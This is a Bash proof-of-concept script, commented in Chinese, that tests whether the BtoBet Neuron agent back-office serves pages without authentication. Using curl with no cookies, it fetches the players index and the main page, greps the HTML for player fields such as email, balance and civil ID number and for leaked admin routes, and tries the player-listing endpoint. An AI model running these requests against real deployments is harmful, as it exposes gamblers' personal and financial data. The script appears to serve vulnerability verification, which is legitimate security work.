#!/usr/bin/env bash
# BtoBet Neuron 代理后台缺失 [Authorize] 验证脚本
# 用法: H=agent.example.com bash btobet_agent_unauth_players_index.sh
set -u
H="${H:-agent.example.com}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo "[*] target = https://$H  (全程不带 Cookie / Authorization)"

echo "[1] /Players/Index"
code=$(curl -sk --noproxy '*' -A "$UA" -o players_index.html \
        -w '%{http_code} %{size_download}' "https://$H/Players/Index")
echo "    -> $code"
grep -o "<title>[^<]*</title>" players_index.html | head -1
grep -o "ajaxSource: '[^']*'" players_index.html | head -5
echo -n "    玩家字段列命中数: "
grep -o '\[aff_Username\]\|\[aff_Email\]\|\[aff_Balance\]\|\[player_CivilIdentificationNumber\]' players_index.html | sort -u | wc -l
grep -o '/Affiliate/LoginOnGamingPortalAsAPlayer' players_index.html | head -1

echo "[2] /Home/main"
curl -sk --noproxy '*' -A "$UA" -o main_page.html \
     -w '    -> %{http_code} %{size_download}\n' "https://$H/Home/main"
echo "    泄露路由样本:"
grep -oE '/(Admin|DashboardSettings|GamingApi|Language|Affiliate)/[A-Za-z]+' main_page.html | sort -u | head -20

echo "[3] 负控: 是否下发会话 Cookie"
if curl -sk --noproxy '*' -D - -o /dev/null "https://$H/Players/Index" | grep -qi '^set-cookie'; then
  echo "    [!] 有 Set-Cookie，可能带残留登录态，结论需复核"
else
  echo "    [ok] 无 Set-Cookie，确认为匿名访问"
fi

echo "[4] 数据面边界: /Players/GetPlayers"
curl -sk --noproxy '*' -A "$UA" -X POST "https://$H/Players/GetPlayers?parentId=" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Requested-With: XMLHttpRequest' \
  -o getplayers.err -w '    -> %{http_code} %{size_download}\n' \
  --data 'page=1&rows=20&sidx=Username&sord=asc&_search=false&nd=1'
head -c 200 getplayers.err; echo

echo "[*] 判定: (1)(2) 均 200 且 (3) 无 Cookie  => 后台页面缺失 [Authorize]，结构/路由泄露成立"